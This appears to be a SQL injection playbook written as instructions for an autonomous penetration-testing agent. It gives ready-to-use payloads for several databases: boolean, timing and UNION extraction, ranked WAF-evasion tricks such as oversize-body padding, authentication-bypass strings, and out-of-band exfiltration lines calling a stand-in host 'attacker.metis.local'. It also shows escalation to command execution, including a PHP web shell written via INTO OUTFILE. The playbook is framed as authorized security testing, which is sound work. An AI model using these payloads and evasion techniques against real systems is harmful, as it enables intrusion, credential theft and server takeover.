---
name: sql_injection
description: SQL injection testing covering boolean differential, statistical timing, union extraction, modern ORMs, and WAF evasion
class: sqli
recipe: sql_injection
tier: core
display_name: SQL Injection (SQLi - Blind, Error-based, Time-based, In-band)
cwe:
- 89
- 564
- 943
keywords:
- sqli
- sql injection
- sql_injection
- database injection
- blind sql
- time-based sql
- boolean-based sql
- union select
closure: every reachable query sink shows parameterization or allowlisting under boolean- and time-based differentials, or injection is proven with a working PoC
---
# SQL Injection (SQLi) Specialist Playbook

SQL injection occurs when untrusted input is interpolated directly into database queries, allowing an attacker to manipulate query structure, bypass authentication, extract confidential data, alter database state, or escalate to remote command execution. On modern bug bounty platforms (HackerOne, Bugcrowd, YesWeHack), classic raw SQL injections are hardened by ORM layers and WAFs. High-bounty SQLi vulnerabilities today focus on **ORM escape hatches, JSON/document SQL operators, dynamic ORDER BY clauses, second-order injections in asynchronous report generators, and GraphQL database resolvers**.

As an autonomous penetration testing agent, your objective is to discover, validate with mathematical certainty, and document exploitable SQL injection without causing database corruption, table locks, or relying on ambiguous responses.

---

## Core Rules for the Agent

1. **Never Self-Certify Ambiguous Status Codes**:
   A `500 Internal Server Error` is NOT proof of SQL injection. It often indicates a generic JSON parse error or unhandled application exception. You MUST prove the database executed your injected logic using a deterministic oracle:
   - **Boolean 3-Way Truth Table**: $R_{\text{true}} \approx R_{\text{baseline}} \neq R_{\text{false}}$ verified with `verify_boolean_differential`.
   - **Statistical Timing Delays**: Latency $\ge \mu + 4.5\text{s}$ on sleep probes reverting to baseline on 0s control probes via `verify_timing_differential`.
   - **Database Error Sinks**: Explicit database error strings (e.g. `pg_query(): Query failed: syntax error at or near...`, `ORA-00933`).
   - **Extracted Metadata**: Database banner (`version()`, `current_user`).
2. **Targeted Probing via Custom Scripts**:
   Write a tailored Python script in `/workspace` (using `httpx` or `requests`) to send syntax probes, numeric and string boolean conditions, and union tests, scanning for database syntax errors across PostgreSQL, MySQL, SQLite, MSSQL, Oracle, and MongoDB.
3. **Capture Exact HTTP Exchange IDs**:
   Always record Caido request IDs for baseline, true probe, and false probe in `http_exchange_ids` when filing `create_vulnerability_report`.

---

## 1. Attack Surface & Modern SQL Injection Vectors

Inspect Caido traffic (`list_requests`, `view_request`) for endpoints interacting with databases:

### 1. Dynamic Sorting & Pagination Clauses
- Parameters: `?order_by=`, `?sort=`, `?direction=`, `?page=`, `?limit=`.
- **Key Nuance**: `ORDER BY` clauses cannot use `UNION` or standard `AND/OR` operators. They require conditional expressions or inline subqueries:
  - `?sort=(CASE+WHEN+(1=1)+THEN+name+ELSE+id+END)`
  - `?order_by=IF(1=1,name,id)`
  - Blind timing: `?sort=id;(SELECT+pg_sleep(5))`

### 2. JSON & Document Column Queries
Modern applications query JSON/JSONB columns using database operators:
- **PostgreSQL**: `WHERE data->>'status' = 'active'` $\rightarrow$ Injecting into unescaped JSON keys or path operators (`#>>`, `->`).
- **MySQL / MariaDB**: `WHERE JSON_EXTRACT(metadata, '$.role') = 'user'`
- **SQLite**: `json_extract(data, '$.id')`

### 3. Modern ORM Escape Hatches & Query Builders
Developers frequently drop down to raw SQL for complex queries:
- **Django**: `.extra(where=['id = %s' % input])`, `.raw("SELECT * FROM table WHERE ...")`.
- **Prisma (Node.js)**: `prisma.$queryRawUnsafe(...)` or string interpolation in `$queryRaw`.
- **Sequelize (Node.js)**: `sequelize.literal("...")` used in `order` or `attributes`.
- **SQLAlchemy (Python)**: `session.execute(text(f"SELECT ... {input}"))`.
- **TypeORM**: `.where("user.name = " + name)` instead of parameter bindings (`:name`).

### 4. Second-Order SQL Injection
Untrusted input is safely stored in the database initially (e.g. profile update, company name, address) but is later concatenated into a raw query by background tasks, invoice generators, audit logging routines, or admin export jobs:
- Look for fields that render in PDF exports, periodic summaries, or batch processing jobs.

---

## 2. Detection & Validation Methodology

### Step 1: Syntax & Delimiter Probing
Test how the backend process handles string escapes without breaking the application:
```text
'
"
`
\
')
")
'))
"))
-- -
#
/*
```
Observe whether the response:
1. Returns a database error message (MySQL `syntax error near...`, PostgreSQL `syntax error at or near...`, SQLite `unrecognized token...`).
2. Drops records or changes response length significantly.
3. Closes strings cleanly when matched with an inline comment (`' -- -` or `' /*`).

### Step 2: Boolean-Blind 3-Way Differential Verification
When error messages are suppressed:
- **Baseline ($R_0$)**: The original unmodified request (e.g. `?id=100`).
- **True Condition ($R_{\text{true}}$)**: An injected tautology (e.g. `?id=100 AND 1=1` or `?id=100' AND '1'='1`).
- **False Condition ($R_{\text{false}}$)**: An injected contradiction (e.g. `?id=100 AND 1=2` or `?id=100' AND '1'='2`).

**Deterministic Verification**:
- Call `verify_boolean_differential(baseline_request_id=r0, true_request_id=r_true, false_request_id=r_false, injected_true_token=true_payload, injected_false_token=false_payload)` (which automatically strips dynamic timestamps, UUIDs, and nonces).
- If $R_0$ matches $R_{\text{true}}$ (similarity $> 0.88$) and distinctly differs from $R_{\text{false}}$, boolean SQL injection is mathematically confirmed.

### Step 3: Statistical Time-Based Delay Verification
When responses are opaque or completely identical regardless of boolean state:
1. **Establish Baseline Latency**: Send 3 unmodified requests to measure mean latency ($\mu$) and standard deviation ($\sigma$).
2. **Inject Controlled Sleep**:
   - **PostgreSQL**: `'; SELECT pg_sleep(5)--` or `' AND (SELECT 1 FROM (SELECT pg_sleep(5))x)-- -`
   - **MySQL**: `' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -` or `1 AND SLEEP(5)`
   - **MSSQL**: `'; WAITFOR DELAY '0:0:5'--`
   - **SQLite**: Heavy recursive CTE query or `randomblob(100000000)`
3. **Inject Control Probe (Zero Delay)**:
   Send `SLEEP(0)` to verify latency returns to baseline ($\le \mu + \sigma$).
4. Call `verify_timing_differential` to mathematically certify that the database delayed execution in response to the injected sleep.

### Step 4: UNION-Based Data Extraction
When query results are reflected on the page:
1. **Determine Column Count**:
   `ORDER BY 1-- -`, `ORDER BY 2-- -`, ..., until an error occurs at column $N+1$.
   Or `UNION SELECT NULL-- -`, `UNION SELECT NULL,NULL-- -`, etc.
2. **Determine Column Types**:
   Replace `NULL` with strings (`'metis_canary'`) or numbers (`12345`) one column at a time until reflected without type-cast errors.
3. **Extract Metadata**:
   - **MySQL**: `UNION SELECT NULL, CONCAT('METIS:', version(), ':', user(), ':', database()), NULL-- -`
   - **PostgreSQL**: `UNION SELECT NULL, 'METIS:' || version() || ':' || current_user, NULL-- -`
   - **MSSQL**: `UNION SELECT NULL, 'METIS:' + @@version + ':' + db_name(), NULL-- -`
   - **SQLite**: `UNION SELECT NULL, 'METIS:' || sqlite_version(), NULL-- -`

---

## 3. Autonomous Metis Tool Orchestration & WAF Evasion

### 1. Autonomous WAF Evasion Engine

**Test the WAF before you try to bypass it.** Send `?id=1 AND 1=1` — a tautology no application
errors on. If that is 403, the WAF parses SQL and evasion research is worth the budget. If it is
200, the WAF is not your obstacle and every family below is wasted requests: go back to the
oracle ladder and find out why the payload did not fire.

**"WAF bypass" is a property of a ruleset version, not of a payload.** The families below are
ranked by whether they still defeat the shipped OWASP CRS, which is the best available proxy for
a modern managed WAF. Cloudflare ships CRS as its OWASP Core Ruleset, so a CRS-covered family is
covered there by default.

**Still worth sending (in this order):**

1. **Oversize-body truncation — the highest-yield family in 2026, and vendors document it.**
   Put ~64-128 KB of benign padding before the payload: `{"pad":"AAAA…","id":"1' OR '1'='1"}`.
   The WAF inspects only up to its body limit; the sink parses the whole body. Cloudflare's
   managed rules inspect up to a size that varies by plan and exposes a `http.request.body.truncated`
   signal; AWS WAF documents 8 KB on ALB by default (up to 64 KB) and 16 KB on CloudFront/API Gateway.
   Oracle: the padded request returns 200 with SQL behaviour while the short request with the same
   payload is 403. Mitigated only by an explicit "block oversize body" rule.
2. **JSON-wrapped payloads** — still live on unpatched appliances, though current CRS added explicit
   coverage (rules 942540/942550 reference the Claroty JSON-in-SQL research). Oracle: the plain form
   is 403 and the wrapped form reaches the sink. The difference is itself the finding: the WAF parses
the body as form data, not JSON.
3. **HTTP parameter pollution against a first-occurrence WAF** — `?id=1&id=1' OR '1'='1`. CRS
   inspects all values, so this is ruleset-dependent; success is evidence about the WAF's parameter
   model, not about SQL. Confirm the framework takes the last value before trusting it.
4. **Multipart or chunked body** where a proxy de-chunks differently from the WAF. Pair with a
   smuggling check rather than treating it as a SQL technique.

**Keep as FINGERPRINTS, not bypasses — do not grind these:**

- **MySQL versioned comments `/*!50000SELECT*/`** — CRS rule 942500 matches this family explicitly
  ("can be used to bypass SQLi detection") and 942440 matches bare `/*!`/`*/`. It is no longer a
  reliable CRS bypass. It *is* a reliable **dialect discriminator**: on MySQL the body executes, on
  Postgres it is an inert comment and the request stays syntactically valid. Use it to answer
  "which engine" — that is what it is now for.
- **`/**/` comment slicing and `%0a`/`%09`/`%0c` whitespace** — CRS normalises comments before
  matching (`t:replaceComments` on 942130/942131/942160/942350/942540/942560, `t:removeCommentsChar`
  on 942190) and matches on `[\s\x0b]` throughout, so these collapse to ordinary whitespace first.
  Fallback only, never primary.
- **Case variation (`uNiOn SeLeCt`)** — case-insensitive matching is universal; this has been dead
  for a decade. It costs one request to confirm, then stop.
- **Double URL-encoding `%2527`** — the sink receives `%27`, not `'`, unless a second decode happens
  downstream. Only worth sending when the fingerprint showed two decode layers.
- **Overlong UTF-8 (`%c0%a7`) and `%u0027`** — overlong forms are invalid per RFC 3629 and `%u`
  decoding is IIS/legacy only. CRS runs `t:urlDecodeUni`. Dead except against an app that NFKC-folds
  *after* the WAF; keep only the **fullwidth → NFKC** case (`%EF%BC%87`) for that target class.

**Still fully valid, engine-side rather than WAF-side:**
   - **Hex String Literals**: `0x61646d696e` instead of `'admin'`
   - **Alternative Operators**: Replace `=` with `LIKE`, `IN (...)`, or `BETWEEN`

### 2. HTTP Zonal Transmutation
When edge WAF rules inspect JSON bodies or query parameters:
- Use `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
- Transmuting JSON requests into `multipart/form-data` routes parameters through different backend parsers, bypassing edge JSON inspection while delivering the payload to the database sink.

### 3. Out-of-Band (OAST) Exfiltration (When Outbound Traffic Permitted)
When responses are completely blind and timing is unstable:
- **MSSQL**: `'; EXEC master..xp_dirtree '\\attacker.metis.local\share';--`
- **PostgreSQL**: `'; COPY (SELECT '') TO PROGRAM 'nslookup attacker.metis.local';--`
- **MySQL**: `AND (SELECT LOAD_FILE('\\\\attacker.metis.local\\a'))-- -`

---

## 4. Exploitation & High-Impact Chaining

1. **Authentication Bypass (Critical)**:
   - In login forms: `' OR 1=1-- -` or `admin'-- -` or `' OR '1'='1`.
   - Verify that an administrative session cookie or JWT is minted.
2. **Administrative Account Takeover & Reset Token Theft (Critical)**:
   - Extract password reset hashes or active session tokens via UNION or boolean-blind extraction from the users table.
3. **Escalation to Remote Code Execution (Critical)**:
   - **MSSQL**: Enable `xp_cmdshell` if privileged.
   - **PostgreSQL**: Execute system commands via `COPY ... FROM PROGRAM 'cmd'` if superuser.
   - **MySQL**: Write web shell via `SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -` if `secure_file_priv` is empty.

---

## 5. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard:

- [ ] **Deterministic Proof**:
  - Extracted database banner / user (`version()`, `database()`).
  - OR statistical timing logs with `verify_timing_differential` (baseline vs 5s delay vs 0s control).
  - OR 3-way boolean diff verified via `verify_boolean_differential`.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs for baseline, true, and false requests (`http_exchange_ids=[...]`).
- [ ] **Attacker Reachability**: Document the exact parameter and route reachable in the target.
- [ ] **Zero Database Corruption**: Ensure no destructive updates (`DROP`, `DELETE`, `TRUNCATE`) were performed.
- [ ] **CWE Tagging**: Set `cwe="CWE-89"`.
